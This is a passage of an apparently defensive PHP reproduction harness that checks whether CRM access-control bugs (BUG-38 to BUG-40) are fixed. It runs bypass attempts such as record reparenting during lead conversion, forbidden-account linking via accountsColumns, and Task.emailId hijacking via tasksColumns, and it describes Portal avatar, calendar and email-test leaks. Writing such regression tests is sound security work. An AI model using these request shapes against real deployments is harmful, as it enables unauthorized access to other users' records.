    $otherMtgRow = $stmtOtherMtg->fetch(PDO::FETCH_ASSOC);
    $otherMtgReparented = !is_array($otherMtgRow)
        || ($otherMtgRow['parent_type'] ?? '') !== Lead::ENTITY_TYPE
        || ($otherMtgRow['parent_id'] ?? '') !== $leadA->getId();
    $otherMtgContactLinked = false;
    if ($newContactAId !== '') {
        $stmtCm = $pdo->prepare(
            'SELECT COUNT(*) FROM contact_meeting WHERE meeting_id = ? AND contact_id = ? AND deleted = 0'
        );
        $stmtCm->execute([$otherLeadMeeting->getId(), $newContactAId]);
        $otherMtgContactLinked = (int) $stmtCm->fetchColumn() > 0;
    }
    $v2EditNoMeetingMutated = $otherMtgReparented || $otherMtgContactLinked;

    $stmtOtherCall = $pdo->prepare('SELECT parent_type, parent_id FROM `call` WHERE id = ?');
    $stmtOtherCall->execute([$otherLeadCall->getId()]);
    $otherCallRow = $stmtOtherCall->fetch(PDO::FETCH_ASSOC);
    $otherCallReparented = !is_array($otherCallRow)
        || ($otherCallRow['parent_type'] ?? '') !== Lead::ENTITY_TYPE
        || ($otherCallRow['parent_id'] ?? '') !== $leadA->getId();
    $otherCallContactLinked = false;
    if ($newContactAId !== '') {
        $stmtCc = $pdo->prepare(
            'SELECT COUNT(*) FROM call_contact WHERE call_id = ? AND contact_id = ? AND deleted = 0'
        );
        $stmtCc->execute([$otherLeadCall->getId(), $newContactAId]);
        $otherCallContactLinked = (int) $stmtCc->fetchColumn() > 0;
    }
    $v2bEditNoCallMutated = $otherCallReparented || $otherCallContactLinked;

    // Check Vector 3: read/edit=no Email MUST stay on Lead:$leadA.
    $stmtEmail = $pdo->prepare('SELECT parent_type, parent_id FROM email WHERE id = ?');
    $stmtEmail->execute([$adminEmail->getId()]);
    $emailRow = $stmtEmail->fetch(PDO::FETCH_ASSOC);
    $v3EmailReparented = !is_array($emailRow)
        || ($emailRow['parent_type'] ?? '') !== Lead::ENTITY_TYPE
        || ($emailRow['parent_id'] ?? '') !== $leadA->getId();

    // Check Vector 4: read/edit=no Document MUST NOT be linked to $newOppId in document_opportunity.
    $v4AdminDocLinkedToOpp = false;
    if ($newOppId !== '') {
        $stmtDocOpp = $pdo->prepare(
            'SELECT COUNT(*) FROM document_opportunity WHERE opportunity_id = ? AND document_id = ? AND deleted = 0'
        );
        $stmtDocOpp->execute([$newOppId, $adminDoc->getId()]);
        $v4AdminDocLinkedToOpp = (int) $stmtDocOpp->fetchColumn() > 0;
    }

    // Run Lead B conversion (Contact referencing edit=no Account, no Opportunity) — Vector 5a/5b.
    $leadBThrewForbidden = false;
    try {
        $convertService->convert(
            $leadB->getId(),
            LeadConvertValues::create()->with(Contact::ENTITY_TYPE, (object) [
                'firstName' => 'Bug38',
                'lastName' => 'ConvertedContactB',
                'accountId' => $readOnlyAccount->getId(),
            ]),
            new LeadConvertParams(true),
        );
    } catch (Forbidden) {
        $leadBThrewForbidden = true;
    }

    $stmtAccDoc = $pdo->prepare(
        'SELECT COUNT(*) FROM account_document WHERE account_id = ? AND document_id = ? AND deleted = 0'
    );
    $stmtAccDoc->execute([$readOnlyAccount->getId(), $callerDoc->getId()]);
    $v5DocLinkedToRoAcc = (int) $stmtAccDoc->fetchColumn() > 0;

    $stmtLeadBMtg = $pdo->prepare('SELECT parent_type, parent_id FROM meeting WHERE id = ?');
    $stmtLeadBMtg->execute([$otherLeadBMeeting->getId()]);
    $leadBMtgRow = $stmtLeadBMtg->fetch(PDO::FETCH_ASSOC);
    $v5bEditNoMtgToRoAcc = !is_array($leadBMtgRow)
        || ($leadBMtgRow['parent_type'] ?? '') !== Lead::ENTITY_TYPE
        || ($leadBMtgRow['parent_id'] ?? '') !== $leadB->getId();

    // Run Lead C conversion (Contact referencing EDITABLE Account, NO Opportunity) — Vector 6a..6f.
    $convertedC = $convertService->convert(
        $leadC->getId(),
        LeadConvertValues::create()->with(Contact::ENTITY_TYPE, (object) [
            'firstName' => 'Bug38',
            'lastName' => 'ConvertedContactC',
            'accountId' => $editableAccount->getId(),
        ]),
        new LeadConvertParams(true),
    );
    $newContactCId = (string) ($convertedC->get('createdContactId') ?? '');

    // Positive control on `else if ($account)` branch: caller own LeadC Meeting MUST reparent to $editableAccount.
    $stmtLeadCOwnMtg = $pdo->prepare('SELECT parent_type, parent_id FROM meeting WHERE id = ?');
    $stmtLeadCOwnMtg->execute([$leadCOwnMeeting->getId()]);
    $leadCOwnMtgRow = $stmtLeadCOwnMtg->fetch(PDO::FETCH_ASSOC);
    $leadCOwnMtgReparentedOk = is_array($leadCOwnMtgRow)
        && ($leadCOwnMtgRow['parent_type'] ?? '') === Account::ENTITY_TYPE
        && ($leadCOwnMtgRow['parent_id'] ?? '') === $editableAccount->getId();

    // Vector 6a/6b: Case-parented Meeting & Call on Lead C MUST stay on Case:$unrelatedCase.
    $stmtLeadCCaseMtg = $pdo->prepare('SELECT parent_type, parent_id FROM meeting WHERE id = ?');
    $stmtLeadCCaseMtg->execute([$leadCCaseMeeting->getId()]);
    $leadCCaseMtgRow = $stmtLeadCCaseMtg->fetch(PDO::FETCH_ASSOC);
    $v6aCaseMtgHijacked = !is_array($leadCCaseMtgRow)
        || ($leadCCaseMtgRow['parent_type'] ?? '') !== CaseObj::ENTITY_TYPE
        || ($leadCCaseMtgRow['parent_id'] ?? '') !== $unrelatedCase->getId();

    $stmtLeadCCaseCall = $pdo->prepare('SELECT parent_type, parent_id FROM `call` WHERE id = ?');
    $stmtLeadCCaseCall->execute([$leadCCaseCall->getId()]);
    $leadCCaseCallRow = $stmtLeadCCaseCall->fetch(PDO::FETCH_ASSOC);
    $v6bCaseCallHijacked = !is_array($leadCCaseCallRow)
        || ($leadCCaseCallRow['parent_type'] ?? '') !== CaseObj::ENTITY_TYPE
        || ($leadCCaseCallRow['parent_id'] ?? '') !== $unrelatedCase->getId();

    // Vector 6c/6d: edit=no Meeting & Call on Lead C MUST stay on Lead:$leadC AND not gain new Contact link.
    $stmtLeadCOtherMtg = $pdo->prepare('SELECT parent_type, parent_id FROM meeting WHERE id = ?');
    $stmtLeadCOtherMtg->execute([$leadCOtherMeeting->getId()]);
    $leadCOtherMtgRow = $stmtLeadCOtherMtg->fetch(PDO::FETCH_ASSOC);
    $leadCOtherMtgRep = !is_array($leadCOtherMtgRow)
        || ($leadCOtherMtgRow['parent_type'] ?? '') !== Lead::ENTITY_TYPE
        || ($leadCOtherMtgRow['parent_id'] ?? '') !== $leadC->getId();
    $leadCOtherMtgContactLinked = false;
    if ($newContactCId !== '') {
        $stmtCmC = $pdo->prepare(
            'SELECT COUNT(*) FROM contact_meeting WHERE meeting_id = ? AND contact_id = ? AND deleted = 0'
        );
        $stmtCmC->execute([$leadCOtherMeeting->getId(), $newContactCId]);
        $leadCOtherMtgContactLinked = (int) $stmtCmC->fetchColumn() > 0;
    }
    $v6cEditNoMtgMutated = $leadCOtherMtgRep || $leadCOtherMtgContactLinked;

    $stmtLeadCOtherCall = $pdo->prepare('SELECT parent_type, parent_id FROM `call` WHERE id = ?');
    $stmtLeadCOtherCall->execute([$leadCOtherCall->getId()]);
    $leadCOtherCallRow = $stmtLeadCOtherCall->fetch(PDO::FETCH_ASSOC);
    $leadCOtherCallRep = !is_array($leadCOtherCallRow)
        || ($leadCOtherCallRow['parent_type'] ?? '') !== Lead::ENTITY_TYPE
        || ($leadCOtherCallRow['parent_id'] ?? '') !== $leadC->getId();
    $leadCOtherCallContactLinked = false;
    if ($newContactCId !== '') {
        $stmtCcC = $pdo->prepare(
            'SELECT COUNT(*) FROM call_contact WHERE call_id = ? AND contact_id = ? AND deleted = 0'
        );
        $stmtCcC->execute([$leadCOtherCall->getId(), $newContactCId]);
        $leadCOtherCallContactLinked = (int) $stmtCcC->fetchColumn() > 0;
    }
    $v6dEditNoCallMutated = $leadCOtherCallRep || $leadCOtherCallContactLinked;

    // Vector 6e: read/edit=no Email on Lead C MUST stay on Lead:$leadC.
    $stmtLeadCEmail = $pdo->prepare('SELECT parent_type, parent_id FROM email WHERE id = ?');
    $stmtLeadCEmail->execute([$leadCAdminEmail->getId()]);
    $leadCEmailRow = $stmtLeadCEmail->fetch(PDO::FETCH_ASSOC);
    $v6eEmailReparented = !is_array($leadCEmailRow)
        || ($leadCEmailRow['parent_type'] ?? '') !== Lead::ENTITY_TYPE
        || ($leadCEmailRow['parent_id'] ?? '') !== $leadC->getId();

    // Vector 6f: read/edit=no Document on Lead C MUST NOT link to $editableAccount in account_document.
    $stmtLeadCAccDoc = $pdo->prepare(
        'SELECT COUNT(*) FROM account_document WHERE account_id = ? AND document_id = ? AND deleted = 0'
    );
    $stmtLeadCAccDoc->execute([$editableAccount->getId(), $leadCAdminDoc->getId()]);
    $v6fAdminDocLinkedToAcc = (int) $stmtLeadCAccDoc->fetchColumn() > 0;

    $controlsOk = $aclSanityOk
        && $ownMeetingReparentedOk
        && $ownCallReparentedOk
        && $leadCOwnMtgReparentedOk;
    $anyBypass = $v1CaseMeetingHijacked
        || $v1bCaseCallHijacked
        || $v2EditNoMeetingMutated
        || $v2bEditNoCallMutated
        || $v3EmailReparented
        || $v4AdminDocLinkedToOpp
        || $v5DocLinkedToRoAcc
        || $v5bEditNoMtgToRoAcc
        || $v6aCaseMtgHijacked
        || $v6bCaseCallHijacked
        || $v6cEditNoMtgMutated
        || $v6dEditNoCallMutated
        || $v6eEmailReparented
        || $v6fAdminDocLinkedToAcc;

    if (!$controlsOk) {
        $status = 'ERROR';
    } elseif ($anyBypass) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_38_ID,
        'status' => $status,
        'expected' => 'Converting Lead A (Opportunity) and Lead C (editable Account) reparents caller own '
            . 'Lead-parented activities (positive controls), while leaving caller Case-parented Meeting/Call on '
            . 'their Case, leaving edit=no Meeting/Call and read/edit=no Email/Document untouched on BOTH '
            . 'Opportunity and Account branches, and on Lead B NOT mutating edit=no Account.',
        'actual' => sprintf(
            'controls(acl=%s, ownMtg=%s, ownCall=%s, leadCOwnMtg=%s); v1Hijack[mtg=%s(%s:%s), call=%s(%s:%s)], '
            . 'v2EditNo[mtgRep=%s/cm=%s, callRep=%s/cc=%s], v3EmailRep=%s, v4DocOpp=%s, '
            . 'v5LeadB[docRoAcc=%s, editNoMtgRoAcc=%s, forb=%s], '
            . 'v6LeadCAccBranch[caseMtg=%s, caseCall=%s, editNoMtg=%s, editNoCall=%s, emailRep=%s, docAcc=%s].',
            $aclSanityOk ? 'YES' : 'NO',
            $ownMeetingReparentedOk ? 'YES' : 'NO',
            $ownCallReparentedOk ? 'YES' : 'NO',
            $leadCOwnMtgReparentedOk ? 'YES' : 'NO',
            $v1CaseMeetingHijacked ? 'YES' : 'NO',
            $caseMtgTypeAfter,
            $caseMtgIdAfter,
            $v1bCaseCallHijacked ? 'YES' : 'NO',
            $caseCallTypeAfter,
            $caseCallIdAfter,
            $otherMtgReparented ? 'YES' : 'NO',
            $otherMtgContactLinked ? 'YES' : 'NO',
            $otherCallReparented ? 'YES' : 'NO',
            $otherCallContactLinked ? 'YES' : 'NO',
            $v3EmailReparented ? 'YES' : 'NO',
            $v4AdminDocLinkedToOpp ? 'YES' : 'NO',
            $v5DocLinkedToRoAcc ? 'YES' : 'NO',
            $v5bEditNoMtgToRoAcc ? 'YES' : 'NO',
            $leadBThrewForbidden ? 'YES' : 'NO',
            $v6aCaseMtgHijacked ? 'YES' : 'NO',
            $v6bCaseCallHijacked ? 'YES' : 'NO',
            $v6cEditNoMtgMutated ? 'YES' : 'NO',
            $v6dEditNoCallMutated ? 'YES' : 'NO',
            $v6eEmailReparented ? 'YES' : 'NO',
            $v6fAdminDocLinkedToAcc ? 'YES' : 'NO',
        ),
        'evidence' => [
            'aclSanityOk' => $aclSanityOk,
            'ownMeetingReparentedOk' => $ownMeetingReparentedOk,
            'ownCallReparentedOk' => $ownCallReparentedOk,
            'leadCOwnMtgReparentedOk' => $leadCOwnMtgReparentedOk,
            'v1CaseMeetingHijacked' => $v1CaseMeetingHijacked,
            'v1bCaseCallHijacked' => $v1bCaseCallHijacked,
            'caseMtgTypeAfter' => $caseMtgTypeAfter,
            'caseMtgIdAfter' => $caseMtgIdAfter,
            'caseCallTypeAfter' => $caseCallTypeAfter,
            'caseCallIdAfter' => $caseCallIdAfter,
            'otherMtgReparented' => $otherMtgReparented,
            'otherMtgContactLinked' => $otherMtgContactLinked,
            'v2EditNoMeetingMutated' => $v2EditNoMeetingMutated,
            'otherCallReparented' => $otherCallReparented,
            'otherCallContactLinked' => $otherCallContactLinked,
            'v2bEditNoCallMutated' => $v2bEditNoCallMutated,
            'v3EmailReparented' => $v3EmailReparented,
            'v4AdminDocLinkedToOpp' => $v4AdminDocLinkedToOpp,
            'leadBThrewForbidden' => $leadBThrewForbidden,
            'v5DocLinkedToRoAcc' => $v5DocLinkedToRoAcc,
            'v5bEditNoMtgToRoAcc' => $v5bEditNoMtgToRoAcc,
            'v6aCaseMtgHijacked' => $v6aCaseMtgHijacked,
            'v6bCaseCallHijacked' => $v6bCaseCallHijacked,
            'v6cEditNoMtgMutated' => $v6cEditNoMtgMutated,
            'v6dEditNoCallMutated' => $v6dEditNoCallMutated,
            'v6eEmailReparented' => $v6eEmailReparented,
            'v6fAdminDocLinkedToAcc' => $v6fAdminDocLinkedToAcc,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-39: `LinkCheck` skips `{link}Columns` payloads sent without `{link}Ids` (letting a caller
 * attach forbidden Accounts via `Contact.accountsColumns`), AND `Email.tasks` omits
 * `additionalAttributeList: ["columns"]` so `readOnly: true` / `FieldUtil` only strips `tasksIds`
 * while `Email.tasksColumns` silently hijacks both own and cross-user `Task.emailId`.
 *
 * @return array<string, mixed>
 */
function runBug39LinkCheckColumnsBypassAndReadOnlyColumns(
    Application $setupApp,
    ApplicationParams $applicationParams,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_39_ID];
    $password = 'Bug39Pass123!';

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    $pdo = $em->getPDO();

    $user = reproCreateRegularUserWithRole($setupApp, 'repro_bug39_user', $password, [
        Account::ENTITY_TYPE => [
            Table::ACTION_READ => Table::LEVEL_OWN,
            Table::ACTION_CREATE => Table::LEVEL_NO,
            Table::ACTION_EDIT => Table::LEVEL_NO,
            Table::ACTION_DELETE => Table::LEVEL_NO,
        ],
        Contact::ENTITY_TYPE => [
            Table::ACTION_CREATE => Table::LEVEL_YES,
            Table::ACTION_READ => Table::LEVEL_OWN,
            Table::ACTION_EDIT => Table::LEVEL_OWN,
            Table::ACTION_DELETE => Table::LEVEL_NO,
        ],
        Email::ENTITY_TYPE => [
            Table::ACTION_CREATE => Table::LEVEL_YES,
            Table::ACTION_READ => Table::LEVEL_OWN,
            Table::ACTION_EDIT => Table::LEVEL_OWN,
            Table::ACTION_DELETE => Table::LEVEL_NO,
        ],
        Task::ENTITY_TYPE => [
            Table::ACTION_CREATE => Table::LEVEL_YES,
            Table::ACTION_READ => Table::LEVEL_OWN,
            Table::ACTION_EDIT => Table::LEVEL_OWN,
            Table::ACTION_DELETE => Table::LEVEL_NO,
        ],
    ]);
    $user->set('emailAddress', 'bug39@example.com');
    $em->saveEntity($user);
    $setupApp->getInjectableFactory()->create(AclCacheClearer::class)->clearForUser($user);

    $readableAccount = $em->createEntity(Account::ENTITY_TYPE, [
        'name' => 'BUG39 Readable Own Account',
        'assignedUserId' => $user->getId(),
    ]);
    $forbiddenAccount = $em->createEntity(Account::ENTITY_TYPE, [
        'name' => 'BUG39 Forbidden Other Account',
    ]);
    $ownTask = $em->createEntity(Task::ENTITY_TYPE, [
        'name' => 'BUG39 Own Task',
        'assignedUserId' => $user->getId(),
    ]);
    $secretTask = $em->createEntity(Task::ENTITY_TYPE, [
        'name' => 'BUG39 Secret Unassigned Task',
    ]);

    $userApp = reproBootAuthenticatedApp($applicationParams, 'repro_bug39_user', $password);
    /** @var Acl $userAcl */
    $userAcl = $userApp->getContainer()->getByClass(Acl::class);
    /** @var ServiceContainer $userServices */
    $userServices = $userApp->getContainer()->get('recordServiceContainer');
    $contactSvc = $userServices->get(Contact::ENTITY_TYPE);
    $emailSvc = $userServices->get(Email::ENTITY_TYPE);

    $aclSanityOk = $userAcl->checkEntityRead($readableAccount)
        && !$userAcl->checkEntityRead($forbiddenAccount)
        && $userAcl->checkEntityRead($ownTask)
        && !$userAcl->checkEntityRead($secretTask);

    // Vector A Positive Control: Contact.create with accountsColumns on readableAccount (no accountsIds) MUST succeed.
    $ctrlContact = $contactSvc->create((object) [
        'firstName' => 'Bug39',
        'lastName' => 'CtrlContact',
        'assignedUserId' => $user->getId(),
        'accountsColumns' => (object) [
            $readableAccount->getId() => (object) ['role' => 'Advisor'],
        ],
    ], CreateParams::create())->getEntity();

    $stmtAccRole = $pdo->prepare(
        'SELECT role FROM account_contact WHERE account_id = ? AND contact_id = ? AND deleted = 0'
    );
    $stmtAccRole->execute([$readableAccount->getId(), $ctrlContact->getId()]);
    $ctrlAccRole = $stmtAccRole->fetchColumn();
    $ctrlAccountColsOk = $ctrlAccRole === 'Advisor';

    // Vector A Attack: Contact.create with accountsColumns targeting forbiddenAccount (NO accountsIds).
    $v1ForbiddenBlocked = false;
    $v1ContactId = null;
    try {
        $v1Contact = $contactSvc->create((object) [
            'firstName' => 'Bug39',
            'lastName' => 'AttackContact',
            'assignedUserId' => $user->getId(),
            'accountsColumns' => (object) [
                $forbiddenAccount->getId() => (object) ['role' => 'CEO'],
            ],
        ], CreateParams::create())->getEntity();
        $v1ContactId = $v1Contact->getId();
    } catch (Forbidden) {
        $v1ForbiddenBlocked = true;
    }

    $v1ForbiddenLinked = false;
    if ($v1ContactId !== null) {
        $stmtForbLink = $pdo->prepare(
            'SELECT COUNT(*) FROM account_contact WHERE account_id = ? AND contact_id = ? AND deleted = 0'
        );
        $stmtForbLink->execute([$forbiddenAccount->getId(), $v1ContactId]);
        $v1ForbiddenLinked = (int) $stmtForbLink->fetchColumn() > 0;
    }

    // Vector B Positive Control: Email.create with readOnly tasksIds MUST strip tasksIds (task.email_id stays NULL).
    $emailSvc->create((object) [
        'name' => 'BUG39 Control Email tasksIds',
        'status' => Email::STATUS_DRAFT,
        'from' => 'bug39@example.com',
        'to' => 'dest@example.com',
        'assignedUserId' => $user->getId(),
        'tasksIds' => [$ownTask->getId()],
    ], CreateParams::create());

    $stmtTaskEmail = $pdo->prepare('SELECT email_id FROM task WHERE id = ?');
    $stmtTaskEmail->execute([$ownTask->getId()]);
    $ownTaskEmailAfterCtrl = $stmtTaskEmail->fetchColumn();
    $ctrlTasksIdsStrippedOk = $ownTaskEmailAfterCtrl === null || $ownTaskEmailAfterCtrl === '';

    // Vector B1 Attack (ownTask only): proves Email.tasks readOnly: true strips tasksColumns independently
    // of LinkCheck (since caller CAN read $ownTask, a LinkCheck-only fix without FieldUtil cannot mask this).
    $v2OwnEmailBlocked = false;
    $v2OwnEmailId = null;
    try {
        $v2OwnEmail = $emailSvc->create((object) [
            'name' => 'BUG39 Attack Email tasksColumns OwnTask',
            'status' => Email::STATUS_DRAFT,
            'from' => 'bug39@example.com',
            'to' => 'dest@example.com',
            'assignedUserId' => $user->getId(),
            'tasksColumns' => (object) [
                $ownTask->getId() => (object) [],
            ],
        ], CreateParams::create())->getEntity();
        $v2OwnEmailId = $v2OwnEmail->getId();
    } catch (Forbidden) {
        $v2OwnEmailBlocked = true;
    }

    // Vector B2 Attack (secretTask only): proves cross-user Task.email_id hijack via tasksColumns is prevented.
    $v2SecretEmailBlocked = false;
    $v2SecretEmailId = null;
    try {
        $v2SecretEmail = $emailSvc->create((object) [
            'name' => 'BUG39 Attack Email tasksColumns SecretTask',
            'status' => Email::STATUS_DRAFT,
            'from' => 'bug39@example.com',
            'to' => 'dest@example.com',
            'assignedUserId' => $user->getId(),
            'tasksColumns' => (object) [
                $secretTask->getId() => (object) [],
            ],
        ], CreateParams::create())->getEntity();
        $v2SecretEmailId = $v2SecretEmail->getId();
    } catch (Forbidden) {
        $v2SecretEmailBlocked = true;
    }

    $stmtTaskEmail->execute([$ownTask->getId()]);
    $ownTaskEmailAfterAttack = $stmtTaskEmail->fetchColumn();
    $v2OwnTaskHijacked = is_string($ownTaskEmailAfterAttack) && $ownTaskEmailAfterAttack !== '';

    $stmtTaskEmail->execute([$secretTask->getId()]);
    $secretTaskEmailAfterAttack = $stmtTaskEmail->fetchColumn();
    $v2SecretTaskHijacked = is_string($secretTaskEmailAfterAttack) && $secretTaskEmailAfterAttack !== '';

    $controlsOk = $aclSanityOk && $ctrlAccountColsOk && $ctrlTasksIdsStrippedOk;

    if (!$controlsOk) {
        $status = 'ERROR';
    } elseif ($v1ForbiddenLinked || !$v1ForbiddenBlocked || $v2OwnTaskHijacked || $v2SecretTaskHijacked) {
        $status = 'REPRODUCED';
    } else {
        $status = 'FIXED';
    }

    return [
        'bugId' => BUG_39_ID,
        'status' => $status,
        'expected' => 'Contact.create with accountsColumns on readable Account succeeds (positive control), '
            . 'Contact.create with accountsColumns on forbidden Account throws Forbidden and creates 0 links, '
            . 'Email.create with readOnly tasksIds leaves Task.emailId null (positive control), and '
            . 'separate Email.create calls with readOnly tasksColumns leave both own and secret Task.emailId null.',
        'actual' => sprintf(
            'controls(acl=%s, ctrlAccCols=%s, ctrlTasksIdsStripped=%s); '
            . 'v1AccCols[blocked=%s, linked=%s]; '
            . 'v2EmailTasksCols[ownBlocked=%s, ownTaskHijacked=%s, secretBlocked=%s, secretTaskHijacked=%s].',
            $aclSanityOk ? 'YES' : 'NO',
            $ctrlAccountColsOk ? 'YES' : 'NO',
            $ctrlTasksIdsStrippedOk ? 'YES' : 'NO',
            $v1ForbiddenBlocked ? 'YES' : 'NO',
            $v1ForbiddenLinked ? 'YES' : 'NO',
            $v2OwnEmailBlocked ? 'YES' : 'NO',
            $v2OwnTaskHijacked ? 'YES' : 'NO',
            $v2SecretEmailBlocked ? 'YES' : 'NO',
            $v2SecretTaskHijacked ? 'YES' : 'NO',
        ),
        'evidence' => [
            'aclSanityOk' => $aclSanityOk,
            'ctrlAccountColsOk' => $ctrlAccountColsOk,
            'ctrlTasksIdsStrippedOk' => $ctrlTasksIdsStrippedOk,
            'v1ForbiddenBlocked' => $v1ForbiddenBlocked,
            'v1ForbiddenLinked' => $v1ForbiddenLinked,
            'v1ContactId' => $v1ContactId,
            'v2OwnEmailBlocked' => $v2OwnEmailBlocked,
            'v2OwnEmailId' => $v2OwnEmailId,
            'v2OwnTaskHijacked' => $v2OwnTaskHijacked,
            'v2SecretEmailBlocked' => $v2SecretEmailBlocked,
            'v2SecretEmailId' => $v2SecretEmailId,
            'v2SecretTaskHijacked' => $v2SecretTaskHijacked,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-40 (Batch SP-A): Five coupled Portal/Stream entry-point ACL bypasses fixed in `ad713e47b5`:
 *   A. `Portal\AclManager::checkUserPermission()` delegates to `InternalAclManager`, letting Portal users
 *      inherit `baselineRoleId` / non-strict permissions for other internal users.
 *   B. `EntryPoints\Avatar` omits `User` read & `avatar` field ACL checks (leaks avatars to Portal & read=own users).
 *   C. `Calendar\Api\GetBusyRanges` & `Calendar\Service::fetchBusyRangesForUsers()` omit Portal denial and run
 *      `workingCalendarFactory` before `accessCheck($user)` (leaking schedules over >20-day spans).
 *   D. `Email\Api\PostSendTest` & `SendService::sendTestEmail()` omit Portal denial & ownership check when
 *      `password: ""` is passed, and evaluate `HostCheck` before ownership/portal authorization.
 *   E. `Console\Commands\AclCheck::run()` misses `return;` after `processPortal()` (falling through to internal
 *      `baselineRoleId` for internal Cases), AND `Hooks\Note\WebSocketSubmit` broadcasts `isInternal=true` Notes
 *      to shared `streamUpdate.{entityType}.{entityId}` topics.
 *
 * @return array<string, mixed>
 */
function runBug40BatchSpAPortalAclAvatarBusyRangesWsSendTest(
    Application $setupApp,
    ApplicationParams $applicationParams,
    string $adminUser,
    string $adminPassword,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_40_ID];
    $password = 'Bug40Pass123!';

    /** @phpstan-ignore function.alreadyNarrowedType */
    if (!extension_loaded('gd') || !function_exists('imagettftext') || !function_exists('imagepng') || !function_exists('imagetypes') || (imagetypes() & IMG_PNG) === 0) {
        return [
            'bugId' => BUG_40_ID,
            'status' => 'ERROR',
            'expected' => 'PHP GD extension with FreeType (imagettftext) and PNG (imagepng/IMG_PNG) must be loaded to execute EntryPoints\\Avatar repro.',
            'actual' => sprintf(
                'Missing GD FreeType/PNG capability: ext-gd=%s, imagettftext=%s, imagepng=%s, imgPngBit=%s.',
                extension_loaded('gd') ? 'YES' : 'NO',
                /** @phpstan-ignore function.alreadyNarrowedType */
                function_exists('imagettftext') ? 'YES' : 'NO',
                /** @phpstan-ignore function.alreadyNarrowedType */
                function_exists('imagepng') ? 'YES' : 'NO',
                /** @phpstan-ignore function.alreadyNarrowedType */
                (function_exists('imagetypes') && (imagetypes() & IMG_PNG) !== 0) ? 'YES' : 'NO',
            ),
            'evidence' => [
                'extGdLoaded' => extension_loaded('gd'),
                /** @phpstan-ignore function.alreadyNarrowedType */
                'imageTtfTextExists' => function_exists('imagettftext'),
                /** @phpstan-ignore function.alreadyNarrowedType */
                'imagePngExists' => function_exists('imagepng'),
                /** @phpstan-ignore function.alreadyNarrowedType */
                'imgPngSupported' => function_exists('imagetypes') && (imagetypes() & IMG_PNG) !== 0,
            ],
            'sourceFile' => $sourceFile,
        ];
    }

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);
    /** @var Config $config */
    $config = $setupApp->getContainer()->getByClass(Config::class);
    $passwordHash = new PasswordHash($config);

    $baselineRole = $em->createEntity(Role::ENTITY_TYPE, [
        'name' => 'repro_bug40_baseline_role',
        Role::FIELD_DATA => (object) [
            CaseObj::ENTITY_TYPE => (object) [
                Table::ACTION_READ => Table::LEVEL_ALL,
                Table::ACTION_STREAM => Table::LEVEL_ALL,
            ],
            Note::ENTITY_TYPE => (object) [
                Table::ACTION_READ => Table::LEVEL_ALL,
            ],
        ],
        'userPermission' => Table::LEVEL_ALL,
        'userCalendarPermission' => Table::LEVEL_NO,
        'assignmentPermission' => Table::LEVEL_ALL,
        'mentionPermission' => Table::LEVEL_ALL,
    ]);

    $restoreConfig = reproSetTempConfig($setupApp, [
        'aclStrictMode' => false,
        'baselineRoleId' => $baselineRole->getId(),
    ]);
    $restoreWsConfig = null;

    $victimEmailAccountId = null;

    try {
        // Generate a real 1x1 PNG avatar via GD.
        $gdImg = imagecreatetruecolor(1, 1);
        if ($gdImg === false) {
            throw new RuntimeException('BUG-40 setup failed: imagecreatetruecolor returned false.');
        }
        ob_start();
        imagepng($gdImg);
        $pngBytes = ob_get_clean();
        unset($gdImg);
        if (!is_string($pngBytes) || $pngBytes === '') {
            throw new RuntimeException('BUG-40 setup failed: failed to generate 1x1 PNG avatar.');
        }

        // Seed shared WorkingTimeCalendar (Mon-Fri 09:00-17:00) for busy-range probing.
        $wtCalendar = $em->createEntity(WorkingTimeCalendar::ENTITY_TYPE, [
            'name' => 'BUG40 Standard Workweek',
            'timeZone' => 'UTC',
            'weekday0' => false,
            'weekday1' => true,
            'weekday2' => true,
            'weekday3' => true,
            'weekday4' => true,
            'weekday5' => true,
            'weekday6' => false,
            'timeRanges' => [['09:00', '17:00']],
        ]);

        // Victim internal user with avatar, working-time calendar, and personal EmailAccount.
        $targetUser = reproCreateRegularUserWithRole($setupApp, 'repro_bug40_target', $password, [
            User::ENTITY_TYPE => [
                Table::ACTION_READ => Table::LEVEL_OWN,
            ],
        ]);
        $targetUser->setMultiple([
            'emailAddress' => 'bug40-victim@example.com',
            'workingTimeCalendarId' => $wtCalendar->getId(),
        ]);
        $em->saveEntity($targetUser);

        /** @var Attachment $avatarAtt */
        $avatarAtt = $em->createEntity(Attachment::ENTITY_TYPE, [
            'name' => 'bug40-avatar.png',
            'type' => 'image/png',
            'role' => Attachment::ROLE_ATTACHMENT,
            'relatedType' => User::ENTITY_TYPE,
            'relatedId' => $targetUser->getId(),
            'field' => 'avatar',
            'contents' => $pngBytes,
        ]);
        $targetUser->set('avatarId', $avatarAtt->getId());
        $em->saveEntity($targetUser);

        $victimEmailAccount = $em->createEntity(EmailAccount::ENTITY_TYPE, [
            'name' => 'BUG40 Victim Personal SMTP',
            'emailAddress' => 'bug40-victim@example.com',
            'assignedUserId' => $targetUser->getId(),
            'status' => EmailAccount::STATUS_ACTIVE,
            'useSmtp' => true,
            'smtpHost' => '93.184.216.34',
            'smtpPort' => 587,
            'smtpAuth' => true,
            'smtpUsername' => 'bug40-victim',
            'smtpPassword' => 'Bug40SecretSmtp!',
            'useImap' => false,
        ]);
        $victimEmailAccountId = $victimEmailAccount->getId();

        // Low-privilege internal user: User read=own, Calendar=true, userCalendarPermission=no, Email=all, EmailAccount=own.
        $lowUser = reproCreateRegularUserWithRole(
            $setupApp,
            'repro_bug40_low',
            $password,
            [
                User::ENTITY_TYPE => [
                    Table::ACTION_READ => Table::LEVEL_OWN,
                ],
                'Calendar' => true,
                Email::ENTITY_TYPE => [
                    Table::ACTION_CREATE => Table::LEVEL_YES,
                    Table::ACTION_READ => Table::LEVEL_ALL,
                    Table::ACTION_EDIT => Table::LEVEL_ALL,
                ],
                EmailAccount::ENTITY_TYPE => [
                    Table::ACTION_CREATE => Table::LEVEL_YES,
                    Table::ACTION_READ => Table::LEVEL_OWN,
                    Table::ACTION_EDIT => Table::LEVEL_OWN,
                ],
            ],
            [
                'userPermission' => Table::LEVEL_NO,
                'userCalendarPermission' => Table::LEVEL_NO,
                'assignmentPermission' => Table::LEVEL_NO,
            ],
        );
